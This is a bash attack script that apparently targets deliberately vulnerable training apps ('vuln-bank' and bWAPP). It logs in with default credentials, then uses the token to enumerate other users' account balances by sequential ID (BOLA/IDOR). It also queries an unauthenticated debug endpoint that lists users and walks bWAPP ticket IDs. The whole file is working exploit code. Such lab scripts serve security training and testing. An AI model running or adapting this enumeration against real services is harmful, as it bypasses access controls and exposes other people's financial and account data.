#!/usr/bin/env bash
# BOLA/IDOR — vuln-bank /check_balance/<account> path param
TARGET=${1:-192.0.2.141}
PORT=8083

echo "[BOLA] Getting alice token..."
TOKEN=$(curl -s -X POST "http://$TARGET:$PORT/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | \
  python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))" 2>/dev/null)

if [[ -z "$TOKEN" ]]; then
  echo "[WARN] alice not found, using admin"
  TOKEN=$(curl -s -X POST "http://$TARGET:$PORT/login" \
    -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"admin123"}' | \
    python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))" 2>/dev/null)
fi

echo "[BOLA] Enumerating other accounts with alice/admin token..."
# Known accounts + enumeration of sequential numbers
ACCOUNTS=("ADMIN001" "7812363877" "0180321723" "4784359486")
# Add brute-force sequential enumeration
for i in $(seq 1000000000 1000000020); do
  ACCOUNTS+=("$i")
done

for acc in "${ACCOUNTS[@]}"; do
  curl -s -w "[BOLA] $acc → %{http_code}\n" --max-time 3 \
    -H "Authorization: Bearer $TOKEN" \
    "http://$TARGET:$PORT/check_balance/$acc" | python3 -c \
    "import sys; d=sys.stdin.read(); print(d[:80])" 2>/dev/null
  sleep 0.1
done

echo "[BOLA] Unauthenticated debug endpoint leak..."
curl -s "http://$TARGET:$PORT/debug/users" | python3 -c \
  "import sys,json; d=json.load(sys.stdin); print(f'Users exposed: {len(d[\"users\"])}')" 2>/dev/null

echo "[BOLA] === bWAPP IDOR (insecure direct object references) ==="
BWAPP_PORT=8082
curl -s -c /tmp/bwapp_bola.txt -X POST "http://$TARGET:$BWAPP_PORT/login.php" \
  -d "login=bee&password=bug&security_level=0&form=submit" -o /dev/null

for id in $(seq 1 15); do
  curl -s -b /tmp/bwapp_bola.txt -b "security_level=0" -o /dev/null \
    -w "[bWAPP-IDOR] ref/$id → %{http_code}\n" \
    "http://$TARGET:$BWAPP_PORT/insecure_direct_object_ref_1.php?ticket_id=$id"
  sleep 0.1
done

echo "[BOLA] Complete"
